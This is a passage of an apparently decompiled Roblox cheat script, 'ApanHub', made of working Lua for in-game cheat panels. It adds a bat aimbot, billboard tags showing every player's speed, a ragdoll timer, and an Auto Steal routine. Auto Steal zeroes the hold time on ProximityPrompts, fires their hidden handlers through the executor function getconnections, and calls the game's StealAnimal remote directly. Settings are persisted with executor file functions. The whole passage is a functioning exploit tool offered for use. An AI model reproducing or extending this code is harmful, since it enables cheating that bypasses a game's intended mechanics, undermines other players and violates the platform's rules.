            local w4 = v77.st.previousHumanoid
            if w4 and w4.Parent then
                w4.AutoRotate = ((v77.st.previousAutoRotate == nil) and true) or v77.st.previousAutoRotate
            elseif w3 then
                w3.AutoRotate = true
            end
        end
        v77.st.previousHumanoid = nil
        v77.st.previousAutoRotate = nil
        v77.reset()
    end
    local v78 = function() -- [fn_2_384]
        if v77.enabled then
            return
        end
        for w4, w5 in ipairs(v76) do
            local w6 = v46[w5]
            if not ((w6 and w6.get) and w6.get()) then
                continue
            end
            pcall(w6.set, false)
        end
        v77.start()
    end
    local v79 = function() -- [fn_2_385]
        v77.stop()
    end
    local v80 = Instance.new("Frame")
    v80.Name = "BatAimbotPanel"
    v80.Size = UDim2.new(1, 0, 0, 90)
    v80.BackgroundColor3 = v6
    v80.BorderSizePixel = 0
    v80.LayoutOrder = 7
    v80.Parent = v45
    local v81 = Instance.new("UICorner", v80)
    v81.CornerRadius = UDim.new(0, 10)
    local v82 = Instance.new("UIStroke", v80)
    v82.Color = v8
    v82.Thickness = 1.5
    local v83 = Instance.new("TextLabel")
    v83.BackgroundTransparency = 1
    v83.Position = UDim2.new(0, 8, 0, 4)
    v83.Size = UDim2.new(0, 120, 0, 16)
    v83.Text = "BAT AIMBOT"
    v83.Font = Enum.Font.GothamBold
    v83.TextSize = 11
    v83.TextColor3 = v12
    v83.TextXAlignment = Enum.TextXAlignment.Left
    v83.Parent = v80
    v52(v80, UDim2.new(0, 8, 0, 26), "Bat Aimbot", UDim2.new(0, 110, 0, 18))
    local v84, v85 = v51(v80, UDim2.new(1, -44, 0, 26), false, function(b1) -- [fn_2_386]
        v74 = b1 == true
        if v74 then
            v78()
        else
            v79()
        end
    end)
    v75 = v85
    v52(v80, UDim2.new(0, 8, 0, 58), "Aimbot Speed", UDim2.new(0, 110, 0, 18))
    local v86 = Instance.new("TextBox")
    v86.Name = "BatAimbotSpeed"
    v86.Size = UDim2.new(0, 36, 0, 22)
    v86.Position = UDim2.new(1, -44, 0, 56)
    v86.BackgroundColor3 = v5
    v86.Text = tostring(v77.speed)
    v86.Font = Enum.Font.GothamBold
    v86.TextSize = 12
    v86.TextColor3 = v10
    v86.TextXAlignment = Enum.TextXAlignment.Center
    v86.ClearTextOnFocus = false
    v86.Parent = v80
    local v87 = Instance.new("UICorner", v86)
    v87.CornerRadius = UDim.new(0, 6)
    local v88 = Instance.new("UIStroke", v86)
    v88.Color = v8
    v88.Thickness = 1.5
    v86:GetPropertyChangedSignal("Text"):Connect(function() -- [fn_2_387]
        local w1 = v86.Text:gsub("%D", "")
        if v86.Text ~= w1 then
            v86.Text = w1
        end
    end)
    local v89 = function() -- [fn_2_388]
        local w1 = tonumber(v86.Text)
        if w1 and (w1 > 0) then
            v77.speed = math.clamp(math.floor(w1), 1, 250)
        end
        v86.Text = tostring(v77.speed)
    end
    v86.FocusLost:Connect(v89)
    v47.apply.BatAimbotSpeed = v89
    v46.BatAimbot = {get = function() -- [fn_2_389]
        return v74
    end, set = function(b1) -- [fn_2_390]
        v74 = b1 == true
        v75(v74)
        if v74 then
            v78()
        else
            v79()
        end
    end}
    v73.CharacterAdded:Connect(function(b1) -- [fn_2_391]
        task.wait(0.5)
        if v74 then
            local w2 = b1:FindFirstChildOfClass("Humanoid")
            if w2 then
                v77.st.previousHumanoid = w2
                v77.st.previousAutoRotate = true
                w2.AutoRotate = false
            end
            v77.reset()
        end
    end)
    v45 = v44.MAIN
    v45 = v44.VISUALS
    local v72 = game:GetService("RunService")
    local v73, v74 = false, false
    local v75 = {}
    v4.onSpeedTheme = function() -- [fn_2_392]
        local w1 = v4.THEMES[v4.themeName].ESP
        for w5, w6 in pairs(v75) do
            pcall(function() -- [fn_2_392_1]
                w6.label.TextColor3 = w1
                local x1 = w6.label:FindFirstChildOfClass("UIStroke")
                if x1 then
                    x1.Color = w1:Lerp(Color3.new(0, 0, 0), 0.78)
                end
            end)
        end
    end
    local v76 = function(b1) -- [fn_2_393]
        local w2 = v75[b1]
        if w2 then
            if w2.gui then
                w2.gui:Destroy()
            end
            v75[b1] = nil
        end
    end
    local v77 = function(b1, b2) -- [fn_2_394]
        local w3 = Instance.new("BillboardGui")
        w3.Name = "ApanSpeedTag"
        w3.Adornee = b2
        w3.Size = UDim2.new(0, 95, 0, 20)
        w3.StudsOffset = Vector3.new(0, 4.4, 0)
        w3.AlwaysOnTop = true
        w3.ResetOnSpawn = false
        w3.Parent = v21
        local w4 = Instance.new("TextLabel")
        w4.BackgroundTransparency = 1
        w4.Size = UDim2.new(1, 0, 1, 0)
        w4.Font = Enum.Font.FredokaOne
        w4.TextSize = 15
        w4.TextColor3 = v4.THEMES[v4.themeName].ESP
        w4.TextStrokeTransparency = 1
        w4.Text = "Speed: 0.0"
        w4.Parent = w3
        local w5 = Instance.new("UIStroke", w4)
        w5.Color = v4.THEMES[v4.themeName].ESP:Lerp(Color3.new(0, 0, 0), 0.78)
        w5.Thickness = 1.5
        v75[b1] = {gui = w3, label = w4, root = b2, lastPos = b2.Position, lastT = os.clock(), smooth = 0}
        return v75[b1]
    end
    local v78 = function(b1) -- [fn_2_395]
        if b1 == v3 then
            return v73
        end
        return v74
    end
    v72.Heartbeat:Connect(function() -- [fn_2_396]
        local w1 = os.clock()
        for w5, w6 in ipairs(v1:GetPlayers()) do
            local w7 = w6.Character
            local w8 = w7 and w7:FindFirstChild("HumanoidRootPart")
            if v78(w6) and w8 then
                local w9 = v75[w6]
                if ((not w9) or (w9.root ~= w8)) or (not w9.gui.Parent) then
                    v76(w6)
                    w9 = v77(w6, w8)
                end
                local w10 = w1 - w9.lastT
                if w10 >= 0.05 then
                    local w11, w12 = w9.lastPos, w8.Position
                    local w13 = Vector3.new(w12.X - w11.X, 0, w12.Z - w11.Z).Magnitude
                    local w14 = w13 / w10
                    if w14 > 500 then
                        local w15 = w8.AssemblyLinearVelocity
                        w14 = Vector3.new(w15.X, 0, w15.Z).Magnitude
                    end
                    w9.smooth = (w9.smooth * 0.5) + (w14 * 0.5)
                    local w15 = w9
                    local w16 = "lastPos"
                    local w17 = w9
                    local w18 = "lastT"
                    local w19, w20 = w12, w1
                    w15[w16] = w19
                    w17[w18] = w20
                    w9.label.Text = string.format("Speed: %.1f", w9.smooth)
                end
                continue
            end
            v76(w6)
        end
    end)
    v1.PlayerRemoving:Connect(v76)
    local v79 = Instance.new("Frame")
    v79.Name = "SpeedDisplayPanel"
    v79.Size = UDim2.new(1, 0, 0, 86)
    v79.BackgroundColor3 = v6
    v79.BorderSizePixel = 0
    v79.LayoutOrder = 5
    v79.Parent = v45
    local v80 = Instance.new("UICorner", v79)
    v80.CornerRadius = UDim.new(0, 10)
    local v81 = Instance.new("UIStroke", v79)
    v81.Color = v8
    v81.Thickness = 1.5
    local v82 = Instance.new("TextLabel")
    v82.BackgroundTransparency = 1
    v82.Position = UDim2.new(0, 8, 0, 4)
    v82.Size = UDim2.new(0, 120, 0, 16)
    v82.Text = "SPEED DISPLAY"
    v82.Font = Enum.Font.GothamBold
    v82.TextSize = 11
    v82.TextColor3 = v12
    v82.TextXAlignment = Enum.TextXAlignment.Left
    v82.Parent = v79
    v52(v79, UDim2.new(0, 8, 0, 26), "My Speed", UDim2.new(0, 100, 0, 18))
    v51(v79, UDim2.new(1, -44, 0, 26), false, function(b1) -- [fn_2_397]
        v73 = b1
    end)
    v52(v79, UDim2.new(0, 8, 0, 58), "Enemy Speed", UDim2.new(0, 100, 0, 18))
    v51(v79, UDim2.new(1, -44, 0, 58), false, function(b1) -- [fn_2_398]
        v74 = b1
    end)
    v46.MySpeed = {get = function() -- [fn_2_399]
        return v73
    end, set = function(b1) -- [fn_2_400]
        v73 = b1
    end}
    v46.EnemySpeed = {get = function() -- [fn_2_401]
        return v74
    end, set = function(b1) -- [fn_2_402]
        v74 = b1
    end}
    v45 = v44.MAIN
    v45 = v44.VISUALS
    local v72 = game:GetService("RunService")
    local v73 = false
    local v74 = 2.5
    local v75 = 1
    local v76 = Color3.fromRGB(255, 247, 232)
    local v77 = "Head"
    local v78, v79, v80 = nil, nil, nil
    local v81 = "idle"
    local v82, v83, v84 = 0, 0, 0
    local v85 = false
    local v86 = function() -- [fn_2_403]
        local w1 = v3:GetAttribute("RagdollEndTime")
        if type(w1) ~= "number" then
            return 0
        end
        return math.max(w1 - workspace:GetServerTimeNow(), 0)
    end
    local v87 = function() -- [fn_2_404]
        if v78 then
            v78:Destroy()
        end
        local w1, w2, w3 = nil, nil, nil
        v78 = w1
        v79 = w2
        v80 = w3
    end
    local v88 = function() -- [fn_2_405]
        if (not v78) or (not v79) then
            return
        end
        if v77 == "Body" then
            v78.Size = UDim2.fromOffset(200, 50)
            v78.StudsOffset = Vector3.new(0, 0.4, 0)
            v79.TextSize = 30
        else
            v78.Size = UDim2.fromOffset(120, 26)
            v78.StudsOffset = Vector3.new(0, 5.9, 0)
            v79.TextSize = 19
        end
    end
    local v89 = function(b1) -- [fn_2_406]
        v87()
        v78 = Instance.new("BillboardGui")
        v78.Name = "ApanRagdollTimerTag"
        v78.Adornee = b1
        v78.AlwaysOnTop = true
        v78.ResetOnSpawn = false
        v78.Enabled = false
        v78.Parent = b1
        v79 = Instance.new("TextLabel")
        v79.BackgroundTransparency = 1
        v79.Size = UDim2.new(1, 0, 1, 0)
        v79.Font = Enum.Font.FredokaOne
        v79.TextColor3 = v76
        v79.TextStrokeTransparency = 1
        v79.Text = ""
        v79.Parent = v78
        local w2 = Instance.new("UIStroke", v79)
        w2.Color = Color3.fromRGB(40, 40, 40)
        w2.Transparency = 0.35
        w2.Thickness = 1.2
        v80 = b1
        v88()
    end
    local v90 = function(b1) -- [fn_2_407]
        local w2 = b1:GetState()
        return (((w2 == Enum.HumanoidStateType.Ragdoll) or (w2 == Enum.HumanoidStateType.FallingDown)) or (w2 == Enum.HumanoidStateType.Physics)) or b1.PlatformStand
    end
    v72.Heartbeat:Connect(function() -- [fn_2_408]
        local w1 = v3.Character
        local w2 = w1 and w1:FindFirstChildOfClass("Humanoid")
        local w3 = w1 and w1:FindFirstChild("HumanoidRootPart")
        if (((not v73) or (not w2)) or (not w3)) or (w2.Health <= 0) then
            if v78 then
                v78.Enabled = false
            end
            v81 = "idle"
            return
        end
        if ((not v78) or (not v78.Parent)) or (v80 ~= w3) then
            v89(w3)
        end
        local w4 = tick()
        local w5 = v86()
        local w6 = v90(w2) or (w5 > 0.05)
        if w6 then
            v83 = w4
        end
        local w7 = w6 or ((w4 - v83) < 0.15)
        if v81 == "idle" then
            if w6 then
                local w8, w9, w10 = "count", w4, false
                v81 = w8
                v82 = w9
                v85 = w10
            end
        end
        if v81 == "count" then
            if w5 > 0.05 then
                v85 = true
            end
            local w8, w9 = nil, nil
            if v85 then
                w8 = w5
                w9 = w5 <= 0.05
            else
                w8 = v74 - (w4 - v82)
                w9 = (w8 <= 0) or (not w7)
            end
            if w9 then
                local w10, w11 = "ready", w4 + v75
                v81 = w10
                v84 = w11
            else
                v79.Text = string.format("%.1f", math.max(w8, 0))
                v78.Enabled = true
            end
        end
        if v81 == "ready" then
            if w4 < v84 then
                v79.Text = "READY!"
                v78.Enabled = true
            else
                v78.Enabled = false
                v81 = "cool"
            end
        end
        if v81 == "cool" then
            v78.Enabled = false
            if not w7 then
                v81 = "idle"
            end
        end
    end)
    v3.CharacterAdded:Connect(function() -- [fn_2_409]
        v81 = "idle"
        v87()
    end)
    local v91 = Instance.new("Frame")
    v91.Name = "RagdollTimerPanel"
    v91.Size = UDim2.new(1, 0, 0, 124)
    v91.BackgroundColor3 = v6
    v91.BorderSizePixel = 0
    v91.LayoutOrder = 6
    v91.Parent = v45
    Instance.new("UICorner", v91).CornerRadius = UDim.new(0, 10)
    local v92 = Instance.new("UIStroke", v91)
    v92.Color = v8
    v92.Thickness = 1.5
    local v93 = Instance.new("TextLabel")
    v93.BackgroundTransparency = 1
    v93.Position = UDim2.new(0, 8, 0, 4)
    v93.Size = UDim2.new(0, 140, 0, 16)
    v93.Text = "RAGDOLL TIMER"
    v93.Font = Enum.Font.GothamBold
    v93.TextSize = 11
    v93.TextColor3 = v12
    v93.TextXAlignment = Enum.TextXAlignment.Left
    v93.Parent = v91
    v52(v91, UDim2.new(0, 8, 0, 26), "Ragdoll Timer", UDim2.new(0, 110, 0, 18))
    local v94, v95 = v51(v91, UDim2.new(1, -44, 0, 26), false, function(b1) -- [fn_2_410]
        v73 = b1
        if not b1 then
            v81 = "idle"
            if v78 then
                v78.Enabled = false
            end
        end
    end)
    v52(v91, UDim2.new(0, 8, 0, 60), "Time (s)", UDim2.new(0, 80, 0, 18))
    local v96 = Instance.new("TextBox")
    v96.Name = "RagTimerDur"
    v96.Size = UDim2.new(0, 44, 0, 22)
    v96.Position = UDim2.new(1, -54, 0, 58)
    v96.BackgroundColor3 = v5
    v96.Text = tostring(v74)
    v96.Font = Enum.Font.GothamBold
    v96.TextSize = 12
    v96.TextColor3 = v10
    v96.TextXAlignment = Enum.TextXAlignment.Center
    v96.ClearTextOnFocus = false
    v96.Parent = v91
    Instance.new("UICorner", v96).CornerRadius = UDim.new(0, 6)
    local v97 = Instance.new("UIStroke", v96)
    v97.Color = v8
    v97.Thickness = 1.5
    local v98 = function() -- [fn_2_411]
        local w1 = tonumber(v96.Text)
        if (w1 and (w1 >= 0.5)) and (w1 <= 10) then
            v74 = math.floor((w1 * 10) + 0.5) / 10
        end
        v96.Text = tostring(v74)
    end
    v96.FocusLost:Connect(v98)
    v47.apply.RagTimerDur = v98
    v52(v91, UDim2.new(0, 8, 0, 92), "Position", UDim2.new(0, 70, 0, 18))
    local v99 = v53(v91, UDim2.new(1, -78, 0, 90), UDim2.new(0, 70, 0, 22), v77, true)
    local v100 = function(b1) -- [fn_2_412]
        v77 = ((b1 == "Body") and "Body") or "Head"
        v99.Text = v77
        v88()
    end
    v99.MouseButton1Click:Connect(function() -- [fn_2_413]
        v100(((v77 == "Head") and "Body") or "Head")
    end)
    v47.ragTimerPos = {get = function() -- [fn_2_414]
        return v77
    end, set = function(b1) -- [fn_2_415]
        v100(b1)
    end}
    v46.RagdollTimer = {get = function() -- [fn_2_416]
        return v73
    end, set = function(b1) -- [fn_2_417]
        v95(b1 == true)
        v73 = b1 == true
    end}
    v45 = v44.MAIN
    v45 = v44.COMBAT
    local v72 = game:GetService("RunService")
    local v73 = game:GetService("ReplicatedStorage")
    local v74 = v3
    local v75 = 60
    local v76 = {70, 80, 85, 90, 95, 100}
    local v77 = 70
    local v78 = false
    local v79 = nil
    local v80 = false
    local v81 = 0
    local v82 = 0
    local v83 = setmetatable({}, {__mode = "k"})
    local v84 = getconnections or get_signal_cons
    local v85 = Instance.new("Frame")
    v85.Name = "AutoStealPanel"
    v85.Size = UDim2.new(1, 0, 0, 122)
    v85.BackgroundColor3 = v6
    v85.BorderSizePixel = 0
    v85.LayoutOrder = 0
    v85.Parent = v45
    local v86 = Instance.new("UICorner", v85)
    v86.CornerRadius = UDim.new(0, 10)
    local v87 = Instance.new("UIStroke", v85)
    v87.Color = v8
    v87.Thickness = 1.5
    local v88 = Instance.new("TextLabel")
    v88.BackgroundTransparency = 1
    v88.Position = UDim2.new(0, 8, 0, 4)
    v88.Size = UDim2.new(0, 120, 0, 16)
    v88.Text = "AUTO STEAL"
    v88.Font = Enum.Font.GothamBold
    v88.TextSize = 11
    v88.TextColor3 = v12
    v88.TextXAlignment = Enum.TextXAlignment.Left
    v88.Parent = v85
    local v89 = Instance.new("ScreenGui")
    v89.Name = "ApanStealBar"
    v89.ResetOnSpawn = false
    v89.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
    v89.Enabled = false
    v89.Parent = v21.Parent
    local v90 = Instance.new("Frame")
    v90.Size = UDim2.new(0, 190, 0, 22)
    v90.Position = UDim2.new(0.5, -95, 0, 70)
    v90.BackgroundColor3 = v6
    v90.BorderSizePixel = 0
    v90.Parent = v89
    Instance.new("UICorner", v90).CornerRadius = UDim.new(0, 8)
    local v91 = Instance.new("UIStroke", v90)
    v91.Color = v8
    v91.Thickness = 1.5
    local v92 = Instance.new("Frame")
    v92.Size = UDim2.new(0, 0, 1, 0)
    v92.BackgroundColor3 = v12
    v92.BorderSizePixel = 0
    v92.Parent = v90
    Instance.new("UICorner", v92).CornerRadius = UDim.new(0, 8)
    local v93 = Instance.new("TextLabel")
    v93.BackgroundTransparency = 1
    v93.Size = UDim2.new(1, 0, 1, 0)
    v93.Text = "0%"
    v93.Font = Enum.Font.GothamBold
    v93.TextSize = 11
    v93.TextColor3 = v10
    v93.Parent = v90
    local v94, v95, v96, v97 = nil, nil, nil, nil
    v90.InputBegan:Connect(function(b1) -- [fn_2_418]
        if (b1.UserInputType == Enum.UserInputType.MouseButton1) or (b1.UserInputType == Enum.UserInputType.Touch) then
            local w2, w3, w4, w5 = true, b1.Position, v90.Position, b1
            v94 = w2
            v95 = w3
            v96 = w4
            v97 = w5
        end
    end)
    v2.InputChanged:Connect(function(b1) -- [fn_2_419]
        if v94 and ((b1.UserInputType == Enum.UserInputType.MouseMovement) or (b1.UserInputType == Enum.UserInputType.Touch)) then
            local w2 = b1.Position - v95
            v90.Position = UDim2.new(v96.X.Scale, v96.X.Offset + w2.X, v96.Y.Scale, v96.Y.Offset + w2.Y)
        end
    end)
    v2.InputEnded:Connect(function(b1) -- [fn_2_420]
        if b1 == v97 then
            v94 = false
        end
    end)
    local v94 = function(b1) -- [fn_2_421]
        b1 = math.clamp(b1, 0, 1)
        v92.Size = UDim2.new(b1, 0, 1, 0)
        v93.Text = math.floor(b1 * 100) .. "%"
    end
    local v95 = function() -- [fn_2_422]
        v94(0)
        v91.Color = v8
    end
    local v96 = function() -- [fn_2_423]
        local w1 = v74.Character
        return w1 and (w1:FindFirstChild("HumanoidRootPart") or w1:FindFirstChild("Torso"))
    end
    local v97 = function(b1) -- [fn_2_424]
        local w2 = b1:FindFirstChild("PlotSign")
        local w3 = w2 and w2:FindFirstChild("YourBase")
        return ((w3 ~= nil) and w3:IsA("BillboardGui")) and (w3.Enabled == true)
    end
    local v98 = function() -- [fn_2_425]
        local w1 = v96()
        local w2 = workspace:FindFirstChild("Plots")
        if (not w1) or (not w2) then
            return nil
        end
        local w3, w4, w5 = nil, nil, math.huge
        for w9, w10 in ipairs(w2:GetChildren()) do
            if not (not v97(w10)) then
                continue
            end
            local w11 = w10:FindFirstChild("AnimalPodiums")
            if w11 then
                for w15, w16 in ipairs(w11:GetChildren()) do
                    local w17 = w16:FindFirstChild("Base")
                    local w18 = w17 and w17:FindFirstChild("Spawn")
                    if not (w18) then
                        continue
                    end
                    local w19 = (w18.Position - w1.Position).Magnitude
                    if (w19 < w5) and (w19 <= v75) then
                        local w20 = w18:FindFirstChild("PromptAttachment")
                        if w20 then
                            for w24, w25 in ipairs(w20:GetChildren()) do
                                if not (w25:IsA("ProximityPrompt") and tostring(w25.ActionText):find("Steal")) then
                                    continue
                                end
                                local w26, w27, w28 = w16, w25, w19
                                w3 = w26
                                w4 = w27
                                w5 = w28
                                break
                            end
                        end
                    end
                end
            end
        end
        return w3, w4, w5
    end
    local v99 = function(b1) -- [fn_2_426]
        local w2 = v96()
        if not w2 then
            return nil
        end
        local w3 = b1.Parent
        local w4 = nil
        while w3 and (w3 ~= workspace) do
            if w3:IsA("Attachment") then
                w4 = w3.WorldPosition
                break
            end
            if w3:IsA("BasePart") then
                w4 = w3.Position
                break
            end
            w3 = w3.Parent
        end
        if not w4 then
            return nil
        end
        local w5 = w2.Position - w4
        return Vector3.new(w5.X, 0, w5.Z).Magnitude
    end
    local v100 = function(b1) -- [fn_2_427]
        local w2 = v83[b1]
        if w2 then
            return w2
        end
        w2 = {hold = {}, trigger = {}}
        if v84 then
            local w3, w4 = pcall(v84, b1.PromptButtonHoldBegan)
            if w3 and (type(w4) == "table") then
                for w8, w9 in ipairs(w4) do
                    if not (type(w9.Function) == "function") then
                        continue
                    end
                    table.insert(w2.hold, w9.Function)
                end
            end
            local w5, w6 = pcall(v84, b1.Triggered)
            if w5 and (type(w6) == "table") then
                for w10, w11 in ipairs(w6) do
                    if not (type(w11.Function) == "function") then
                        continue
                    end
                    table.insert(w2.trigger, w11.Function)
                end
            end
        end
        v83[b1] = w2
        return w2
    end
    local v101 = function(b1, b2) -- [fn_2_428]
        if v80 then
            return
        end
        v80 = true
        v81 = v81 + 1
        local w3 = v81
        local w4 = v100(b1)
        local w5 = v77 / 100
        local w6 = 1.3 * w5
        local w7 = function() -- [fn_2_428_1]
            return (v78 and v80) and (w3 == v81)
        end
        local w8 = function() -- [fn_2_428_2]
            if w3 == v81 then
                v80 = false
                v95()
            end
        end
        local w9 = tick()
        local w10 = 0
        local w11 = nil
        v95()
        v91.Color = v12
        local w12 = nil
        w12 = v72.Heartbeat:Connect(function() -- [fn_2_428_3]
            if not w7() then
                w12:Disconnect()
                return
            end
            local x1 = w11 or tick()
            v94(((x1 - w9) - w10) / 1.3)
        end)
        task.spawn(function() -- [fn_2_428_4]
            pcall(function() -- [fn_2_428_4_1]
                b1.HoldDuration = 0
            end)
            for x4, x5 in ipairs(w4.hold) do
                task.spawn(x5)
            end
            while w7() and ((tick() - w9) < w6) do
                local x1 = v99(b1)
                if (not x1) or (x1 > v75) then
                    break
                end
                task.wait()
            end
            if not w7() then
                if w12 then
                    w12:Disconnect()
                end
                w8()
                return
            end
            v94(w5)
            w11 = tick()
            local x1 = math.max((2.99 - w6) - math.max(1.3 - w6, 0), 0.05)
            local x2 = tick()
            while w7() do
                if (tick() - x2) >= x1 then
                    break
                end
                local x3 = v99(b1)
                if (not x3) or (x3 > v75) then
                    if w12 then
                        w12:Disconnect()
                    end
                    w8()
                    return
                end
                if x3 <= 6 then
                    w10 = w10 + (tick() - w11)
                    w11 = nil
                    break
                end
                task.wait()
            end
            if not w7() then
                if w12 then
                    w12:Disconnect()
                end
                w8()
                return
            end
            local x3 = math.max(1.3 - w6, 0.05)
            local x4 = tick()
            while w7() and ((tick() - x4) < x3) do
                task.wait()
            end
            if w7() then
                pcall(function() -- [fn_2_428_4_2]
                    for y4, y5 in ipairs(w4.trigger) do
                        task.spawn(y5)
                    end
                    local y1 = v73:FindFirstChild("StealAnimal")
                    if y1 and b2 then
                        y1:FireServer(b2.Name)
                    end
                    b1:Fire()
                end)
            end
            if w12 then
                w12:Disconnect()
            end
            w8()
        end)
    end
    local v102 = function() -- [fn_2_429]
        v81 = v81 + 1
        v80 = false
        if v79 then
            v79:Disconnect()
            v79 = nil
        end
        v95()
    end
    local v103 = function(b1) -- [fn_2_430]
        v78 = b1 == true
        v89.Enabled = v78
        v102()
        if not v78 then
            return
        end
        pcall(function() -- [fn_2_430_1]
            local x1 = workspace:FindFirstChild("Plots")
            if x1 then
                for x5, x6 in ipairs(x1:GetDescendants()) do
                    if not (x6:IsA("ProximityPrompt")) then
                        continue
                    end
                    pcall(function() -- [fn_2_430_1_1]
                        x6.HoldDuration = 0
                    end)
                end
            end
        end)
        v79 = v72.Heartbeat:Connect(function() -- [fn_2_430_2]
            if (not v78) or v80 then
                return
            end
            if tick() < v82 then
                return
            end
            v82 = tick() + 0.08
            local x1, x2 = v98()
            if x1 and x2 then
                v101(x2, x1)
            end
        end)
    end
    v52(v85, UDim2.new(0, 8, 0, 26), "Auto Steal", UDim2.new(0, 100, 0, 18))
    local v104, v105 = v51(v85, UDim2.new(1, -44, 0, 26), false, function(b1) -- [fn_2_431]
        v103(b1)
    end)
    v46.AutoSteal = {get = function() -- [fn_2_432]
        return v78
    end, set = function(b1) -- [fn_2_433]
        v103(b1)
        v105(b1)
    end}
    v52(v85, UDim2.new(0, 8, 0, 58), "Radius", UDim2.new(0, 90, 0, 18))
    local v106 = Instance.new("TextBox")
    v106.Name = "StealRadius"
    v106.Size = UDim2.new(0, 40, 0, 22)
    v106.Position = UDim2.new(1, -48, 0, 56)
    v106.BackgroundColor3 = v5
    v106.Text = tostring(v75)
    v106.Font = Enum.Font.GothamBold
    v106.TextSize = 12
    v106.TextColor3 = v10
    v106.TextXAlignment = Enum.TextXAlignment.Center
    v106.ClearTextOnFocus = false
    v106.Parent = v85
    Instance.new("UICorner", v106).CornerRadius = UDim.new(0, 6)
    local v107 = Instance.new("UIStroke", v106)
    v107.Color = v8
    v107.Thickness = 1.5
    v106:GetPropertyChangedSignal("Text"):Connect(function() -- [fn_2_434]
        local w1 = v106.Text:gsub("[^%d]", "")
        if v106.Text ~= w1 then
            v106.Text = w1
        end
    end)
    local v108 = function() -- [fn_2_435]
        local w1 = tonumber(v106.Text)
        if w1 then
            v75 = math.clamp(w1, 1, 250)
        end
        v106.Text = tostring(v75)
    end
    v106.FocusLost:Connect(v108)
    v47.apply.StealRadius = v108
    v52(v85, UDim2.new(0, 8, 0, 90), "Pause %", UDim2.new(0, 90, 0, 18))
    local v109 = v53(v85, UDim2.new(1, -62, 0, 90), UDim2.new(0, 54, 0, 22), tostring(v77) .. "%", true)
    local v110 = function(b1) -- [fn_2_436]
        local w2, w3 = v76[1], math.huge
        for w7, w8 in ipairs(v76) do
            local w9 = math.abs((tonumber(b1) or 70) - w8)
            if not (w9 < w3) then
                continue
            end
            local w10, w11 = w8, w9
            w2 = w10
            w3 = w11
        end
        v77 = w2
        v109.Text = tostring(w2) .. "%"
    end
    v109.MouseButton1Click:Connect(function() -- [fn_2_437]
        local w1 = 1
        for w5, w6 in ipairs(v76) do
            if not (w6 == v77) then
                continue
            end
            w1 = w5
        end
        v110(v76[(w1 % (#v76)) + 1])
    end)
    v47.stealPause = {get = function() -- [fn_2_438]
        return v77
    end, set = v110}
    v74.CharacterAdded:Connect(function() -- [fn_2_439]
        v80 = false
        v81 = v81 + 1
        v95()
    end)
    v45 = v44.MAIN
    v45 = v44.VISUALS
    local v72 = game:GetService("HttpService")
    local v73 = "ApanHub_" .. (tostring(v3.UserId) .. ".json")
    local v74 = {"NormalSpeed", "CarrySpeed", "LargerNormalSpeed", "LargerCarrySpeed", "LockRange", "StealRadius", "BypassSpeed", "AimbotSpeed", "BypassV3Speed", "BatAimbotSpeed", "AutoBatDist", "RagTimerDur", "UIScaleBox", "ButtonScaleBox", "StretchValue"}
    local v75 = {["DropPanel:26"] = true, ["ModesPanel:122"] = true, ["InstaResetPanel:26"] = true, ["BatBypassPanel:26"] = true, ["BatAimbotPanel:26"] = true}
    local v76 = function() -- [fn_2_440]
        return ((type(writefile) == "function") and (type(readfile) == "function")) and (type(isfile) == "function")
    end
    local v77 = function() -- [fn_2_441]
        local w1 = {toggles = {}, boxes = {}, buttons = {}}
        for w5, w6 in pairs(v48) do
            if not ((not v75[w5]) and (not w5:match("^AutoPanel"))) then
                continue
            end
            w1.toggles[w5] = (w6.get() and true) or false
        end
        for w5, w6 in ipairs(v74) do
            local w7 = v22:FindFirstChild(w6, true)
            if not (w7) then
                continue
            end
            w1.boxes[w6] = w7.Text
        end
        local w2 = v22.Position
        w1.hub = {xs = w2.X.Scale, xo = w2.X.Offset, ys = w2.Y.Scale, yo = w2.Y.Offset}
        if v47.getButtons then
            w1.buttons = v47.getButtons()
        end
        if v47.getHiddenButtons then
            w1.hiddenButtons = v47.getHiddenButtons()
        end
        if v47.arMode then
            w1.arMode = v47.arMode.get()
        end
        if v47.tpCamLock then
            w1.tpCamLock = v47.tpCamLock.get()
        end
        if v47.dropModeCtl then
            w1.dropMode = v47.dropModeCtl.get()
        end
        if v47.autoBatMode then
            w1.autoBatMode = v47.autoBatMode.get()
        end
        if v47.bypassMode then
            w1.bypassMode = v47.bypassMode.get()
        end
        if v47.ragTimerPos then
            w1.ragTimerPos = v47.ragTimerPos.get()
        end
        if v47.animPack then
            w1.animPack = v47.animPack.get()
        end
        if v47.stealVersion then
            w1.stealVersion = v47.stealVersion.get()
        end
        if v47.stealPause then
            w1.stealPause = v47.stealPause.get()
        end
        if v47.afterDropMode then
            w1.afterDropMode = v47.afterDropMode.get()
        end
        return w1
    end
    local v78 = function(b1) -- [fn_2_442]
        if type(b1) ~= "table" then
            return
        end
        if b1.hiddenButtons and v47.setHiddenButtons then
            pcall(v47.setHiddenButtons, b1.hiddenButtons)
        end
        for w5, w6 in pairs(b1.boxes or {}) do
            local w7 = v22:FindFirstChild(w5, true)
            if not (w7 and (type(w6) == "string")) then
                continue
            end
            w7.Text = w6
            if v47.apply[w5] then
                pcall(v47.apply[w5])
            end
        end
        for w5, w6 in pairs(b1.toggles or {}) do
            local w7 = v48[w5]
            if not ((w7 and (not v75[w5])) and (w7.get() ~= w6)) then
                continue
            end
            pcall(w7.set, w6)
        end
        if b1.arMode and v47.arMode then
            pcall(v47.arMode.set, b1.arMode)
        end
        if (b1.tpCamLock ~= nil) and v47.tpCamLock then
            pcall(v47.tpCamLock.set, b1.tpCamLock)
        end
        if b1.dropMode and v47.dropModeCtl then
            pcall(v47.dropModeCtl.set, b1.dropMode)
        end
        if b1.autoBatMode and v47.autoBatMode then
            pcall(v47.autoBatMode.set, b1.autoBatMode)
        end
        if b1.bypassMode and v47.bypassMode then
            pcall(v47.bypassMode.set, b1.bypassMode)
        end
        if b1.ragTimerPos and v47.ragTimerPos then
            pcall(v47.ragTimerPos.set, b1.ragTimerPos)
        end
        if b1.animPack and v47.animPack then
            pcall(v47.animPack.set, b1.animPack)
        end
        if b1.stealVersion and v47.stealVersion then
            pcall(v47.stealVersion.set, b1.stealVersion)
        end
        if b1.stealPause and v47.stealPause then
            pcall(v47.stealPause.set, b1.stealPause)
        end
        if b1.afterDropMode and v47.afterDropMode then
            pcall(v47.afterDropMode.set, b1.afterDropMode)
        end
        local w2 = b1.hub
        if ((type(w2) == "table") and tonumber(w2.xo)) and tonumber(w2.yo) then
            v22.Position = UDim2.new(tonumber(w2.xs) or 0, w2.xo, tonumber(w2.ys) or 0, w2.yo)
        end
